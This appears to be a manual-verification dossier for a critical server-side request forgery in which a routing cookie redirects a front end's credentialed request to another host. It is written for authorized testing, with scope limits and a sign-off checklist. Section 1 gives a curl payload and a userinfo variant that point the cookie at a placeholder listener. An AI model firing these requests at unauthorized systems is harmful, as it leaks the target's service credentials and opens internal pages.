MANUAL VERIFICATION REQUIRED — DO NOT AUTO-RUN

# Check dossier — `routing-cookie-ssrf`

Classification: **critical** (P1)
Reason: `SSRF` — a cookie value selects the upstream host, and the front end
attaches its own machine credentials to the request it makes. The server leaves
the target with its own identity, which is why this is not a scanner probe: it
needs an operator-controlled listener and an explicit opt-in.

Category: `SSRF`
Draft/YAML: `not authored`
Scope line: a target you own or are explicitly authorized to test. Never point
the routing value at a third party, and never at a cloud metadata address.

## 1. What would be sent

Identify the cookie that names a backend (names like `X-AnonResource-Backend`,
`backend`, `upstream`, `target`, `proxy-host`), then point it at a host you
control:

```bash
curl -i 'https://TARGET/owa/auth/x.js' \
  -H 'Cookie: X-AnonResource-Backend=https://YOUR-LISTENER/' \
  -H 'User-Agent: Mozilla/5.0'
```

If the value must be a bare host, use `YOUR-LISTENER:443`; if the parser accepts
userinfo, `https://x@YOUR-LISTENER/` is the shape that moves the host without
changing the scheme.

## 2. Expected if the target is weak

A request arrives at your listener from the target's egress address, carrying
the front end's own authentication (a `Negotiate` header, a service token, or a
session cookie the client never had). The response body may be the internal
page rendered through the static-resource path.

## 3. How to tell it apart from a false positive

A proxy that validates the host against an allowlist will answer 400/502 and
your listener stays quiet. A hit on the listener from a *different* source (a
scanner, a health check) is not evidence — correlate by timestamp and by the
path you sent. If the listener receives the request without any server-side
credential, it is a plain open proxy, still a finding but a different one.

## 4. Limits and warnings

- The target makes an outbound connection on your behalf. Use a listener you
  own, and take it down afterwards.
- Never aim at `169.254.169.254`, `127.0.0.1` or an internal range. That turns a
  proof into an intrusion.
- Stop after the first confirmed hit; repeating it adds nothing.

## 5. Human sign-off

- [ ] the listener is mine and logged
- [ ] the cookie name was identified from the application, not guessed
- [ ] no internal address was used
- [ ] the hit was correlated with the exact request I sent
